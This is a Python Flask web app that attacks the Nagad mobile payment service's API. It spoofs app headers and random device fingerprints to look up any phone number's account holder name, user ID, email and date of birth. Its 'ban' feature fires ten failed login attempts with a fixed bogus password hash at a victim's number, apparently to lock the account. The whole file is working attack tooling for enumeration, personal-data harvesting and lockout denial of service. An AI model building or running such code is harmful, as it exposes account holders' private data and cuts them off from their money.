from flask import Flask, render_template, request, jsonify, session
import requests
import random
import string
import threading
import json
from functools import wraps
import secrets

app = Flask(__name__)
app.secret_key = secrets.token_hex(16)

# Store ongoing ban operations
active_bans = {}

# Helper Functions
def generate_random_fgp():
    """Generate a random X-KM-DEVICE-FGP value"""
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=64))

def generate_session_id():
    """Generate a unique session ID"""
    return secrets.token_hex(8)

# Routes
@app.route('/')
def index():
    return render_template('index.html')

@app.route('/check-user', methods=['GET', 'POST'])
def check_user():
    if request.method == 'POST':
        phone_number = request.form.get('phone_number')
        
        if not phone_number:
            return render_template('check_user.html', error="Phone number is required")
        
        # Define the URL for checking user status
        url = "https://app2.mynagad.com:20002/api/user/check-user-status-for-log-in"
        
        # Define the query parameters
        params = {
            "msisdn": phone_number
        }
        
        # Define the headers
        headers = {
            "Host": "app2.mynagad.com:20002",
            "User-Agent": "okhttp/3.14.9",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip",
            "X-KM-User-AspId": "100012345612345",
            "X-KM-User-Agent": "ANDROID/1164",
            "X-KM-DEVICE-FGP": generate_random_fgp(),
            "X-KM-Accept-language": "bn",
            "X-KM-AppCode": "01"
        }
        
        try:
            # Make the GET request
            response = requests.get(url, headers=headers, params=params, timeout=10)
            
            if response.status_code == 200:
                try:
                    data = response.json()
                    # Filter and prepare specific fields
                    user_info = {
                        "name": data.get("name", "N/A"),
                        "userId": data.get("userId", "N/A"),
                        "status": data.get("status", "N/A"),
                        "msisdn": data.get("msisdn", phone_number),
                        "email": data.get("email", "N/A"),
                        "dateOfBirth": data.get("dateOfBirth", "N/A")
                    }
                    return render_template('check_user.html', user_info=user_info, phone=phone_number)
                except json.JSONDecodeError:
                    return render_template('check_user.html', error="Failed to parse response as JSON.")
            else:
                return render_template('check_user.html', error=f"Request failed with status code: {response.status_code}")
        
        except requests.exceptions.RequestException as e:
            return render_template('check_user.html', error=f"Request error: {str(e)}")
    
    return render_template('check_user.html')

@app.route('/ban', methods=['GET', 'POST'])
def ban_page():
    if request.method == 'POST':
        phone_number = request.form.get('phone_number')
        
        if not phone_number:
            return render_template('ban.html', error="Phone number is required")
        
        # Generate a session ID for this ban operation
        session_id = generate_session_id()
        active_bans[session_id] = {
            'phone': phone_number,
            'status': 'starting',
            'requests_sent': 0,
            'total_requests': 10,
            'responses': []
        }
        
        # Start the ban process in background
        thread = threading.Thread(target=process_ban, args=(session_id, phone_number))
        thread.daemon = True
        thread.start()
        
        return render_template('ban.html', ban_started=True, session_id=session_id, phone=phone_number)
    
    return render_template('ban.html')

@app.route('/ban-status/<session_id>')
def ban_status(session_id):
    """Get the status of a ban operation"""
    if session_id in active_bans:
        return jsonify(active_bans[session_id])
    return jsonify({'error': 'Session not found'}), 404

def process_ban(session_id, phone_number):
    """Process the ban requests in background"""
    # Define the URL for login
    url = 'https://app2.mynagad.com:20002/api/login'
    
    # Define the base headers
    base_headers = {
        'Host': 'app2.mynagad.com:20002',
        'User-Agent': 'okhttp/3.14.9',
        'Connection': 'Keep-Alive',
        'Accept-Encoding': 'gzip',
        'Content-Type': 'application/json; charset=UTF-8',
        'X-KM-UserId': '1894306',
        'X-KM-User-AspId': '100012345612345',
        'X-KM-User-Agent': 'ANDROID/1164',
        'X-KM-Accept-language': 'bn',
        'X-KM-AppCode': '01'
    }
    
    # Define the payload
    payload = {
        "aspId": "100012345612345",
        "mpaId": None,
        "password": "2EE1A4C2B1F11F0CA375D1429E7902A1D84B900348AE65E624C83B1589FF2E27",
        "username": phone_number
    }
    
    # Update status
    active_bans[session_id]['status'] = 'in_progress'
    
    # Send 10 POST requests
    for i in range(10):
        try:
            headers = base_headers.copy()
            headers['X-KM-DEVICE-FGP'] = generate_random_fgp()
            
            response = requests.post(url, headers=headers, json=payload, timeout=5)
            
            response_data = {
                'request_number': i + 1,
                'status_code': response.status_code,
                'response_text': response.text[:100] + '...' if len(response.text) > 100 else response.text
            }
            
            active_bans[session_id]['responses'].append(response_data)
            active_bans[session_id]['requests_sent'] = i + 1
            
        except requests.exceptions.RequestException as e:
            active_bans[session_id]['responses'].append({
                'request_number': i + 1,
                'error': str(e)
            })
            active_bans[session_id]['requests_sent'] = i + 1
    
    active_bans[session_id]['status'] = 'completed'

# API Endpoints for AJAX requests
@app.route('/api/check-user', methods=['POST'])
def api_check_user():
    data = request.get_json()
    phone_number = data.get('phone_number')
    
    if not phone_number:
        return jsonify({'error': 'Phone number is required'}), 400
    
    url = "https://app2.mynagad.com:20002/api/user/check-user-status-for-log-in"
    params = {"msisdn": phone_number}
    
    headers = {
        "Host": "app2.mynagad.com:20002",
        "User-Agent": "okhttp/3.14.9",
        "Connection": "Keep-Alive",
        "Accept-Encoding": "gzip",
        "X-KM-User-AspId": "100012345612345",
        "X-KM-User-Agent": "ANDROID/1164",
        "X-KM-DEVICE-FGP": generate_random_fgp(),
        "X-KM-Accept-language": "bn",
        "X-KM-AppCode": "01"
    }
    
    try:
        response = requests.get(url, headers=headers, params=params, timeout=10)
        
        if response.status_code == 200:
            try:
                data = response.json()
                user_info = {
                    "name": data.get("name", "N/A"),
                    "userId": data.get("userId", "N/A"),
                    "status": data.get("status", "N/A"),
                    "msisdn": data.get("msisdn", phone_number),
                    "email": data.get("email", "N/A"),
                    "dateOfBirth": data.get("dateOfBirth", "N/A")
                }
                return jsonify({'success': True, 'data': user_info})
            except json.JSONDecodeError:
                return jsonify({'error': 'Failed to parse response as JSON'}), 500
        else:
            return jsonify({'error': f'Request failed with status code: {response.status_code}'}), response.status_code
    
    except requests.exceptions.RequestException as e:
        return jsonify({'error': f'Request error: {str(e)}'}), 500

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)